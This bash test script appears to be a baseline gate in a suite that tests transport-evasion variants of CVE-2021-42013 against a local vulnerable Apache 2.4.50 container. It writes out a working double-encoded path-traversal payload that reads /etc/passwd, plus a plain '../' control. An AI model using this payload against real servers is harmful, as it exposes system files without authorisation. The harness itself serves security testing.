#!/bin/bash
# BASELINE GATE for Category 2 (Raw TCP Required).
#
# Sends the CVE-2021-42013 traversal target over raw TCP as a SINGLE, plain,
# well-formed HTTP/1.1 GET — no evasion technique applied (no pipelining, no
# chunked framing, no smuggling, no malformed request line, no header tricks).
# This is the minimal exploit payload the vulnerability itself enables; every
# other Category 2 case ONLY adds a transport-evasion technique on top of it.
#
# If this baseline does NOT leak, the environment is wrong (container down,
# patched Apache, wrong port) — so run_all.sh refuses to run any evasion suite.
# A second control proves the container is the vulnerable 2.4.50: the plain
# `..` traversal the 2.4.50 fix blocks must NOT leak.
set -u
DIR=test_baseline
mkdir -p "$DIR"
. ./testlib.sh
ensure_apache

CVE="/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd"

echo "== 0. Baseline gate: plain single GET, no evasion, must leak =="
plain_case baseline_plain_cve_leak "$CVE" yes

echo "== 0b. Control: plain ../ traversal is blocked on vulnerable 2.4.50 =="
plain_case baseline_plain_dotdot_noleak "/icons/../../../../etc/passwd" no

finish